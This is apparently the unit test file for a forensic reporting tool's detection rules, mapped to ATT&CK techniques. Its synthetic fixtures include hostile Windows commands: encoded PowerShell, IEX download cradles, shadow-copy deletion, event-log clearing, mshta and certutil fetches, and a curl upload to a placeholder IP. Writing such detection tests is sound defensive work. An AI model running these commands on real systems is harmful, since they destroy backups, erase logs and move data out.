import json
from time import perf_counter
import unittest

import support
from dfir_report.model import Collection, Evidence, utc
from dfir_report.rules import RULES, rule_findings


def row(kind, data, number=1, minute=1, scope="LAB-WIN-01"):
    return Evidence("synthetic", kind, "", utc(f"2026-12-13T07:{minute:02d}:00Z"),
                    "", data, "synthetic", number, scope, scope, f"E-{number:06d}")


def process(command, number=1, minute=1, parent=704, scope="LAB-WIN-01"):
    return row("process", {"CommandLine": command, "Ppid": parent}, number, minute, scope)


def event(event_id, data=None, number=1, minute=1, **fields):
    return row("event", {"EventID": event_id, "EventData": data or {}, **fields}, number, minute)


BASE64_COMMAND = "QQBB" * 12
EVENTLOG = "Microsoft-Windows-Eventlog"


class RuleTests(unittest.TestCase):
    def fires(self, rule, techniques, *evidence, severity=None):
        matches = [finding for finding in rule_findings(evidence) if finding.rule_id == rule]
        self.assertTrue(matches, rule)
        for match in matches:
            self.assertEqual(match.severity, severity or RULES[rule].severity)
            self.assertTrue(match.reason)
            self.assertTrue(match.evidence_ids)
            self.assertTrue(match.techniques)
            self.assertEqual({technique.id for technique in match.techniques}, techniques)
            self.assertTrue(all(technique.name for technique in match.techniques))
        return matches

    def quiet(self, rule, *evidence):
        self.assertNotIn(rule, [finding.rule_id for finding in rule_findings(evidence)])

    def test_r01_fires(self):
        self.fires("R01", {"T1059.001"}, process(r'"C:\Windows\powershell.exe" -EnCoDeDcOmMaNd ' + BASE64_COMMAND))
        self.fires("R01", {"T1059.001"}, process("powershell.exe -nop -w hidden -enc " + BASE64_COMMAND))
        self.fires("R01", {"T1059.001"}, event(4104, {"ScriptBlockText": "powershell -EncodedCommand " + BASE64_COMMAND}))

    def test_r01_quiet(self):
        self.quiet("R01", process("powershell.exe -NoProfile -WindowStyle Normal"))
        self.quiet("R01", process("notepad.exe -e foo"),
                   process(f'notepad.exe "powershell.exe -enc {BASE64_COMMAND}"'),
                   process(f"pwsh.exe -eq {BASE64_COMMAND}"), process("pwsh -enc TEFC"),
                   process("pwsh -enc " + BASE64_COMMAND + "!"),
                   process("pwsh -w hidden-file"),
                   event(4104, {"ScriptBlockText": "powershell -WindowStyle hidden"}))

    def test_r01_normal_module_script_block_stays_quiet(self):
        script = """
function Get-LabValue {
    <#
    .SYNOPSIS
    Returns a synthetic value.
    .DESCRIPTION
    The caller can pass -EncodedCommand to PowerShell for encoded or hidden jobs.
    #>
    param($a, $b, $x)
    if ($a -eq $b) {
        Write-Host -e $x
    }
}
"""
        self.quiet("R01", event(4104, {"ScriptBlockText": script}))

    def test_r01_script_block_decodes_and_executes_content(self):
        for script in (
            '$decoded = [Convert]::FromBase64String($lab); IEX $decoded',
            '$decoded = $lab.FromBase64String($text); Invoke-Expression $decoded',
            'IEX ((New-Object Net.WebClient).DownloadString($labUrl))',
            "IEX(New-Object -TypeName 'System.Net.WebClient').DownloadString($labUrl)",
            'Invoke-Expression (Invoke-WebRequest $labUrl).Content',
            'iwr $labUrl | IEX',
            '(New-Object\n Net.WebClient).DownloadString($labUrl) | IEX',
        ):
            with self.subTest(script=script):
                self.fires("R01", {"T1059.001"}, event(4104, {"ScriptBlockText": script}))

    def test_r01_command_line_sources_and_token_forms(self):
        for flag in ("-e", "-ec", "-enc", "-encodedcommand"):
            with self.subTest(flag=flag):
                self.fires("R01", {"T1059.001"}, process(f"pwsh {flag} '{BASE64_COMMAND}'"))
        args = "-enc " + BASE64_COMMAND
        self.fires("R01", {"T1059.001"}, event(4688, {"NewProcessName": r"C:\Windows\powershell.exe",
                                       "CommandLine": args}))
        self.fires("R01", {"T1059.001"}, row("cmdline", {"Process": "pwsh.exe", "Args": args}))
        self.fires("R01", {"T1059.001"}, row("service", {"PathName": "cmd.exe /c powershell.exe " + args}))
        self.fires("R01", {"T1059.001"}, process(f'cmd.exe /c "powershell.exe {args}"'))
        self.fires("R01", {"T1059.001"}, row("task", {"Command": "pwsh.exe", "Arguments": args}))
        self.fires("R01", {"T1059.001"}, row("startup", {"Details": "powershell.exe " + args}))

    def test_r02_fires(self):
        self.fires("R02", {"T1082", "T1087.001"}, process("systeminfo", 1, 1),
                   process("whoami.exe /all", 2, 3), process("net user", 3, 11))

    def test_r02_quiet(self):
        self.quiet("R02", process("systeminfo", 1, 1), process("whoami", 2, 3),
                   process("systeminfo", 3, 4), process("hostname", 4, 5, 808),
                   process("ipconfig", 5, 5, scope="LAB-WIN-02"),
                   process("quser", 6, 15))

    def test_r02_combined_discovery_command_and_followups(self):
        detections = self.fires("R02", {"T1082"},
                                process(r"cmd /c systeminfo & reg query HKLM\Software\LAB", 1, 1),
                                process("hostname", 2, 2), process("whoami", 3, 3))
        self.assertEqual(len(detections), 1)
        self.assertEqual(detections[0].evidence_ids, ["E-000001", "E-000002"])

    def test_r03_fires(self):
        for command in ("vssadmin delete shadows", "wmic shadowcopy delete",
                        "wbadmin delete catalog", "bcdedit /set recoveryenabled no"):
            with self.subTest(command=command):
                self.fires("R03", {"T1490"}, process(command))

    def test_r03_quiet(self):
        self.quiet("R03", process("vssadmin list shadows"), process("bcdedit /enum"))

    def test_r04_fires(self):
        self.fires("R04", {"T1489"}, process('net stop "LAB Service A"', 1, 1),
                   process("sc.exe stop LAB_B", 2, 3),
                   process("Stop-Service -Name 'LAB_C','LAB_D','LAB_E'", 3, 8))
        self.fires("R04", {"T1489"}, process("Stop-Service -Name 'LAB_A','LAB_B','LAB_C','LAB_D'"))

    def test_r04_quiet(self):
        self.quiet("R04", process('net stop "LAB_A"', 1, 1), process("sc stop LAB_A", 2, 2),
                   process("Stop-Service LAB_B", 3, 3), process("net stop LAB_C", 4, 14))

    def test_r05_fires(self):
        self.fires("R05", {"T1486"}, row("startup", {"Name": "README.txt",
                                         "OSPath": r"C:\Users\labuser\Desktop\README.txt"}))
        self.fires("R05", {"T1486"}, event(11, {"TargetFilename": r"C:\Users\labuser\HOW_TO_LAB.txt"}))

    def test_r05_quiet(self):
        self.quiet("R05", event(11, {"TargetFilename": r"C:\Windows\README.txt"}))

    def test_r06_fires(self):
        self.fires("R06", {"T1543.003"}, row("service", {"PathName": r"%TEMP%\lab-service.exe"}))
        for path in (r"C:\Users\labuser\Downloads\lab.exe", r"\\LAB-HOST\share\lab.exe",
                     r"C:\Windows\System32\cmd.exe /c lab-script.cmd",
                     r'"C:\Windows\System32\rundll32.exe" lab.dll,LabEntry',
                     r"\??\C:\Windows\System32\mshta.exe http://lab.invalid/lab.hta"):
            with self.subTest(path=path):
                self.fires("R06", {"T1543.003"}, event(7045, {"ImagePath": path}))

    def test_r06_quiet(self):
        for name, path in (
            ("VMware VMCI", r"\SystemRoot\System32\drivers\vmci.sys"),
            ("vSockets", r"%SystemRoot%\System32\drivers\vsock.sys"),
            ("VMware Alias Manager", r'"C:\Program Files\VMware\VMware Tools\VGAuthService.exe"'),
            ("Printer Extensions", r"C:\Windows\System32\PrintIsolationHost.exe"),
            ("VMware pointing devices", r"C:\Windows\System32\drivers\vmmouse.sys"),
            ("Synthetic x86 service", r"C:\Program Files (x86)\LAB\Service.exe --service"),
            ("Synthetic Microsoft service", r"%ProgramData%\Microsoft\LAB\service.exe"),
            ("Synthetic bare launcher", r"C:\Windows\System32\cmd.exe"),
        ):
            with self.subTest(name=name):
                self.quiet("R06", event(7045, {"ServiceName": name, "ImagePath": path}),
                           row("service", {"Name": name, "PathName": path}))

    def test_r06_programdata_service_is_medium_and_checks_service_dll(self):
        self.fires("R06", {"T1543.003"}, event(7045, {"ImagePath": r"C:\ProgramData\LAB\service.exe"}),
                   severity="medium")
        self.fires("R06", {"T1543.003"}, row("service", {"PathName": r"C:\Windows\System32\svchost.exe -k LAB",
                                          "ServiceDll": r"%ProgramData%\LAB\svc.dll"}),
                   severity="medium")

    def test_r07_fires(self):
        self.fires("R07", {"T1053.005"}, row("task", {"Command": "powershell.exe",
                                       "Arguments": "-enc " + BASE64_COMMAND}))
        self.fires("R07", {"T1053.005"}, row("task", {"Command": r"C:\Windows\System32\mshta.exe",
                                       "Arguments": "https://lab.invalid/lab.hta",
                                       "Authenticode": {"Trusted": "trusted"}}))
        self.fires("R07", {"T1053.005"}, event(4698, {"TaskName": "LAB Updater"}))

    def test_r07_quiet(self):
        self.quiet("R07", row("task", {"Command": r"C:\Windows\System32\cleanmgr.exe"}))
        self.quiet("R07", row("task", {
            "TaskName": r"\Microsoft\Windows\Windows Defender\Windows Defender Scheduled Scan",
            "Command": r"c:\programdata\microsoft\windows defender\platform\LAB\MpCmdRun.exe",
            "Arguments": r"-Scan -ScanType 2"}))
        self.quiet("R07", row("task", {
            "TaskName": "OneDrive Synthetic Update", "OSPath": r"C:\Windows\System32\Tasks\LAB",
            "Command": r"C:\Users\labuser\AppData\Local\Microsoft\OneDrive\OneDrive.exe",
            "Authenticode": {"Trusted": "trusted", "SubjectName": "CN=Microsoft Corporation, C=US"}}))

    def test_r07_user_writable_tasks_without_matching_trust_are_medium(self):
        for path, signature in (
            (r"C:\ProgramData\Lab\updater.exe", {}),
            (r"C:\Users\labuser\AppData\Local\Microsoft\OneDrive\OneDrive.exe", {"Trusted": False}),
            (r"%LocalAppData%\Microsoft\OneDrive\OneDrive.exe",
             {"Trusted": True, "SubjectName": "Synthetic Other Vendor LLC"}),
        ):
            with self.subTest(path=path):
                self.fires("R07", {"T1053.005"}, row("task", {"Command": path, "Authenticode": signature}),
                           severity="medium")

    def test_r07_windows_system_profile_onedrive_task_is_quiet(self):
        command = (r"c:\windows\system32\config\systemprofile\appdata\local\microsoft\onedrive"
                   r"\onedrivestandaloneupdater.exe")
        self.quiet("R07", row("task", {"Command": command, "Arguments": "/update"}))
        self.fires("R07", {"T1053.005"}, row("task", {
            "Command": command, "Arguments": "& mshta.exe https://lab.invalid/lab.hta"}))

    def test_r07_task_creation_uses_the_collection_window(self):
        collection = Collection("lab.zip", scope="LAB-WIN-01", start=utc("2026-12-13T07:02:00Z"),
                                end=utc("2026-12-13T07:04:00Z"))
        rows = [event(4698, number=minute, minute=minute) for minute in range(1, 6)]
        findings = list(rule_findings(rows, [collection]))
        self.assertEqual([(finding.rule_id, finding.severity, finding.evidence_ids,
                           {technique.id for technique in finding.techniques})
                          for finding in findings],
                         [("R07", "high", [item.id], {"T1053.005"}) for item in rows[1:4]])

    def test_r08_fires(self):
        self.fires("R08", {"T1547.001"}, row("startup", {"OSPath": r"HKCU\Software\CurrentVersion\RunOnce\LAB",
                                         "Details": r"C:\Users\labuser\lab.exe"}), severity="medium")
        self.fires("R08", {"T1547.001"}, row("startup", {"OSPath": r"C:\Users\labuser\Startup\LAB.lnk"}),
                   severity="medium")
        for command in (r"%TEMP%\lab.exe", r"C:\Users\Public\lab.exe",
                        r"C:\Users\labuser\Downloads\lab.exe",
                        r"powershell.exe -File C:\LAB\lab.ps1",
                        r"mshta.exe https://lab.invalid/lab.hta",
                        r"C:\Windows\System32\wscript.exe C:\LAB\lab.vbs"):
            with self.subTest(command=command):
                self.fires("R08", {"T1547.001"}, row("startup", {"OSPath": r"HKCU\Software\CurrentVersion\Run",
                                                 "Details": command}))

    def test_r08_quiet(self):
        self.quiet("R08", row("startup", {"OSPath": r"HKCU\Software\CurrentVersion\Run",
                                         "Details": r"C:\Windows\System32\lab.exe"}))

    def test_r08_onedrive_autorun_and_explicitly_untrusted_vendor_target(self):
        startup = {"Name": "OneDrive", "OSPath": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
                   "Details": r'"C:\Users\labuser\AppData\Local\Microsoft\OneDrive\OneDrive.exe" /background'}
        self.fires("R08", {"T1547.001"}, row("startup", startup), severity="low")
        self.fires("R08", {"T1547.001"}, row("startup", startup | {"Authenticode": {"Trusted": "unsigned"}}),
                   severity="medium")
        self.fires("R08", {"T1547.001"}, row("startup", startup | {"Details": r"%AppData%\LAB\lab.exe"}),
                   severity="medium")

    def test_r09_fires(self):
        self.fires("R09", {"T1070.001"}, process("wevtutil.exe cl Security"))
        self.fires("R09", {"T1070.001"}, process('powershell.exe -Command "Clear-EventLog -LogName System"'))
        self.fires("R09", {"T1070.001"}, process("Remove-EventLog -LogName LAB"))

    def test_r09_quiet(self):
        self.quiet("R09", event(4624), process("wevtutil.exe qe Security"),
                   event(1102, Channel="System", Provider=EVENTLOG),
                   event(104, Channel="Security", Provider=EVENTLOG),
                   event(4104, {"ScriptBlockText": "# Example: Clear-EventLog"}))

    def test_r09_modern_deployment_1102_stays_quiet(self):
        self.quiet("R09", event(1102, Channel="Microsoft-Windows-ModernDeployment-Diagnostics-Provider/Admin",
                               Provider="Microsoft-Windows-ModernDeployment-Diagnostics-Provider",
                               Message="Management service created"),
                   event(1102, Channel="Security",
                         Provider="Microsoft-Windows-ModernDeployment-Diagnostics-Provider"))

    def test_r09_security_1102(self):
        self.fires("R09", {"T1070.001"}, event(1102, Channel="Security", Provider=EVENTLOG))

    def test_r09_system_104(self):
        self.fires("R09", {"T1070.001"}, event(104, Channel="System", Provider=EVENTLOG.upper()))

    def test_r10_fires(self):
        for command in ("Compress-Archive LAB LAB.zip", "7z a LAB.7z LAB",
                        "rar a LAB.rar LAB", "tar -czf LAB.tgz LAB"):
            self.fires("R10", {"T1560.001"}, process(command))

    def test_r10_quiet(self):
        self.quiet("R10", process("7z l LAB.7z"), process("tar -xf LAB.tgz"))

    def test_r11_fires(self):
        self.fires("R11", {"T1070.004"}, process("del /q /f LAB.zip"))
        self.fires("R11", {"T1070.004"}, process(r"Remove-Item -Recurse C:\Users\labuser\stage\LAB"))

    def test_r11_quiet(self):
        self.quiet("R11", process("del /q LAB.txt"), process("Remove-Item -Recurse LAB"))

    def test_r12_fires(self):
        self.fires("R12", {"T1041"}, row("connection", {"Name": "mshta.exe", "Raddr.IP": "10.10.10.12"}))
        self.fires("R12", {"T1105"}, process("certutil -urlcache LAB"))
        self.fires("R12", {"T1105"}, process("bitsadmin /transfer LAB"))
        self.fires("R12", {"T1041"}, process("curl --upload-file LAB.zip 10.10.10.12"))

    def test_r12_quiet(self):
        self.quiet("R12", row("connection", {"Name": "cmd.exe", "Raddr.IP": "::ffff:127.0.0.1"}),
                   row("connection", {"Name": "explorer.exe", "Raddr.IP": "10.10.10.12"}),
                   process("curl -f 10.10.10.12"))

    def test_long_nonmatching_command_through_all_rules(self):
        fragment = "bcdedit wmic shadowcopy certutil bitsadmin curl LAB "
        command = (fragment * (10_000_000 // len(fragment) + 1))[:10_000_000]
        evidence = process(command)
        start = perf_counter()
        self.assertEqual(list(rule_findings([evidence])), [])
        elapsed = perf_counter() - start
        self.assertLess(elapsed, 2, f"10 MB command took {elapsed:.3f}s")
        self.assertIs(evidence.raw["CommandLine"], command)

    def test_text_fields_are_limited_to_first_64_kib(self):
        padding = "é" * (32 * 1024)
        indicator = "powershell -EncodedCommand " + BASE64_COMMAND
        self.fires("R01", {"T1059.001"}, process(indicator + " " + padding))
        self.fires("R01", {"T1059.001"}, event(4104, json.dumps({
            "ScriptBlockText": indicator + " " + padding})))
        for evidence in (process(padding + "; " + indicator),
                         row("startup", {"Details": padding + "; " + indicator}),
                         event(4104, {"ScriptBlockText": padding + "; [Convert]::FromBase64String($lab)"})):
            self.assertEqual(list(rule_findings([evidence])), [])

    def test_rule_coverage_has_both_cases(self):
        for rule_id, rule in RULES.items():
            self.assertTrue(rule.technique_ids, rule_id)
            self.assertTrue(hasattr(self, f"test_{rule_id.lower()}_fires"))
            self.assertTrue(hasattr(self, f"test_{rule_id.lower()}_quiet"))
